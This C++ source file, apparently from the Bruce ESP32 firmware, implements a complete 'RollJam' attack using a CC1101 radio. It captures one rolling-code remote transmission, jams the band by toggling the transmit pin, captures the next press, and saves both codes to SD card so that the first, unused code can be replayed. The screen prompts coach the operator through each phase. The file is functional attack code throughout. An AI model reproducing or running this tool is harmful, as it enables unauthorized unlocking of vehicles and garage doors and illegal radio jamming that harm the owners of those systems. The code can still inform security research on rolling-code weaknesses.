#include "rf_rolljam.h"
#include "core/display.h"
#include "core/mykeyboard.h"
#include "core/sd_functions.h"
#include "core/type_convertion.h"
#include "protocols/rf_codec.h" // rf_decode_ook(durations, out, skipStream)
#include "protocols/rf_decoder.h"
#include "protocols/rf_keeloq.h"
#include "rf_send.h"
#include "rf_utils.h"
#include <ELECHOUSE_CC1101_SRC_DRV.h>
#include <globals.h>

#define ROLLJAM_JAM_MS 400
#define ROLLJAM_POST_JAM_RX_MS 3000
#define ROLLJAM_RSSI_THRESHOLD -65

static const char *rolljam_status_text[] = {
    "WAITING FOR CODE #1",
    "JAMMING...",
    "WAITING FOR CODE #2",
    "CAPTURED!",
    "FAILED"
};

static void display_status(int phase, float freq, int rssi, int signals) {
    drawMainBorderWithTitle("RollJam Attack");
    tft.setTextSize(FP);
    int y = BORDER_PAD_Y + FM * LH + 4;
    int lineH = tft.fontHeight(1) + 2;
    uint16_t accent = getComplementaryColor2(bruceConfig.priColor);

    tft.setTextColor(bruceConfig.priColor, bruceConfig.bgColor);
    tft.setCursor(10, y);
    tft.printf("Freq: %.2f MHz", freq);
    y += lineH;

    tft.setTextColor(accent, bruceConfig.bgColor);
    tft.setCursor(10, y);
    tft.printf("RSSI: %d dBm", rssi);
    y += lineH;

    tft.setTextColor(bruceConfig.priColor, bruceConfig.bgColor);
    tft.setCursor(10, y);
    tft.printf("Codes: %d/2", signals);
    y += lineH + 4;

    tft.fillRect(10, y, tftWidth - 20, lineH + 6, accent);
    tft.setTextColor(bruceConfig.bgColor, accent);
    tft.setTextSize(FM);
    tft.drawCentreString(rolljam_status_text[phase], tftWidth / 2, y + 3, 1);

    y += lineH + 14;
    tft.setTextSize(FP);
    tft.setTextColor(bruceConfig.secColor, bruceConfig.bgColor);

    if (phase == 0) {
        tft.setCursor(10, y);
        tft.print("Press remote button now");
        y += lineH;
        tft.setCursor(10, y);
        tft.print("Code #1 will be captured");
        y += lineH;
        tft.setCursor(10, y);
        tft.print("then jammer activates");
    } else if (phase == 1) {
        tft.setTextColor(TFT_RED, bruceConfig.bgColor);
        tft.setCursor(10, y);
        tft.print("JAMMING - press remote again!");
        y += lineH;
        tft.fillRoundRect(tftWidth / 2 - 40, y, 80, 14, 3, TFT_RED);
    } else if (phase == 2) {
        tft.setTextColor(TFT_YELLOW, bruceConfig.bgColor);
        tft.setCursor(10, y);
        tft.print("Listening for code #2...");
        y += lineH;
        tft.setCursor(10, y);
        tft.print("Press remote button again");
    } else if (phase == 3) {
        tft.setTextColor(TFT_GREEN, bruceConfig.bgColor);
        tft.setCursor(10, y);
        tft.print("Two codes captured!");
        y += lineH;
        tft.setCursor(10, y);
        tft.print("Code #1 can be replayed");
    }

    tft.setTextColor(bruceConfig.priColor, bruceConfig.bgColor);
    tft.setCursor(10, tftHeight - BORDER_PAD_X - FP * LH - 2);
    tft.print("[ESC] Cancel");
}

static bool wait_for_signal(float freq, int timeoutMs, RfCodes &out) {
    unsigned long start = millis();
    int rssi_samples = 0;

    while (millis() - start < (unsigned long)timeoutMs) {
        if (check(EscPress)) return false;

        int rssi = ELECHOUSE_cc1101.getRssi();
        if (rssi > ROLLJAM_RSSI_THRESHOLD) {
            rssi_samples++;
            if (rssi_samples > 3) {
                RfRxSession rx;
                // Radio is already configured for RX at freq by rf_rolljam();
                // without radioReady=true begin() would re-init it to rfFreq.
                if (!rx.begin(true)) return false;

                unsigned long captureStart = millis();
                bool gotSignal = false;

                while (millis() - captureStart < 1000) {
                    std::vector<int> durations;
                    if (rx.poll(durations)) {
                        // rf_decode_ook with skipStream lives in rf_codec; the
                        // 2-arg declaration in rf_decoder.h has no definition.
                        if (rf_decode_ook(durations, out, false)) {
                            out.frequency = (uint32_t)(freq * 1000000);
                            gotSignal = true;
                            break;
                        }
                        String _data;
                        bool hasCrc = false;
                        uint64_t crc = 0;
                        std::vector<int> indexed;
                        int rawBits = 0, rawTe = 0;
                        if (rf_build_raw(durations, _data, hasCrc, crc, indexed, rawBits, rawTe) > 10) {
                            out.frequency = (uint32_t)(freq * 1000000);
                            out.protocol = "RAW";
                            out.preset = "Ook270Async";
                            out.data = _data;
                            out.key = crc;
                            out.Bit = rawBits;
                            out.te = rawTe;
                            gotSignal = true;
                            break;
                        }
                    }
                    if (check(EscPress)) { rx.end(); return false; }
                    delay(5);
                }
                rx.end();
                return gotSignal;
            }
        } else {
            rssi_samples = 0;
        }

        delay(10);
    }
    return false;
}

static void do_jam(float freq, int durationMs) {
    if (!initRfModule("tx", freq)) return;

    unsigned long start = millis();
    int txPin = bruceConfigPins.CC1101_bus.io0;
    pinMode(txPin, OUTPUT);

    while (millis() - start < (unsigned long)durationMs) {
        for (int i = 0; i < 50; i++) {
            digitalWrite(txPin, HIGH);
            delayMicroseconds(4);
            digitalWrite(txPin, LOW);
            delayMicroseconds(2);
        }
        if (check(EscPress)) break;
    }

    digitalWrite(txPin, LOW);
    deinitRfModule();
}

static bool save_code(const RfCodes &code, int num) {
    FS *saveFs;
    if (!getFsStorage(saveFs)) return false;

    String folder = "/BruceRF/rolljam";
    if (!saveFs->exists(folder)) saveFs->mkdir(folder);

    char filename[64];
    unsigned long now = millis();
    snprintf(filename, sizeof(filename), "code_%d_%lu.sub", num, now);

    File file = saveFs->open(String(folder) + "/" + String(filename), FILE_WRITE, true);
    if (!file) return false;

    String out = rf_subghz_header(code.frequency / 1000000.0);
    if (code.protocol == "RAW") {
        out += "Preset: " + String(code.preset) + "\n";
        out += "Protocol: RAW\n";
        out += "RAW_Data: " + code.data;
    } else {
        out += "Preset: " + String(code.preset) + "\n";
        out += "Protocol: " + (code.protocol == "" ? "RcSwitch" : code.protocol) + "\n";
        out += "Bit: " + String(code.Bit) + "\n";
        char hex[64];
        decimalToHexString(code.key, hex);
        out += "Key: " + String(hex) + "\n";
        out += "TE: " + String(code.te) + "\n";
    }
    file.print(out);
    file.close();
    return true;
}

void rf_rolljam() {
    if (bruceConfigPins.rfModule != CC1101_SPI_MODULE) {
        displayError("RollJam needs CC1101!", true);
        return;
    }

    float freq = bruceConfigPins.rfFreq;
    if (freq < 280) freq = 433.92;

    if (!initRfModule("rx", freq)) {
        displayError("CC1101 init failed", true);
        return;
    }
    ELECHOUSE_cc1101.setRxBW(256);

    RollJamCapture result;
    result.frequency = freq;
    result.captured = false;

    int phase = 0;
    int signals = 0;
    bool running = true;

    while (running) {
        if (check(EscPress)) { running = false; break; }

        int rssi = ELECHOUSE_cc1101.getRssi();
        display_status(phase, freq, rssi, signals);

        if (phase == 0) {
            if (wait_for_signal(freq, 100, result.code1)) {
                signals = 1;
                phase = 1;
                do_jam(freq, ROLLJAM_JAM_MS);
                phase = 2;
                initRfModule("rx", freq);
                ELECHOUSE_cc1101.setRxBW(256);
            }
        } else if (phase == 2) {
            if (wait_for_signal(freq, ROLLJAM_POST_JAM_RX_MS, result.code2)) {
                signals = 2;
                phase = 3;
                result.captured = true;

                if (save_code(result.code1, 1) && save_code(result.code2, 2)) {
                    displaySuccess("Saved to /BruceRF/rolljam/", true);
                } else {
                    displayError("Save failed", true);
                }

                delay(2000);
                running = false;
            } else {
                displayError("Timeout - try again", true);
                phase = 0;
                signals = 0;
                initRfModule("rx", freq);
                ELECHOUSE_cc1101.setRxBW(256);
            }
        }

        delay(20);
    }

    deinitRfModule();
    returnToMenu = true;
}
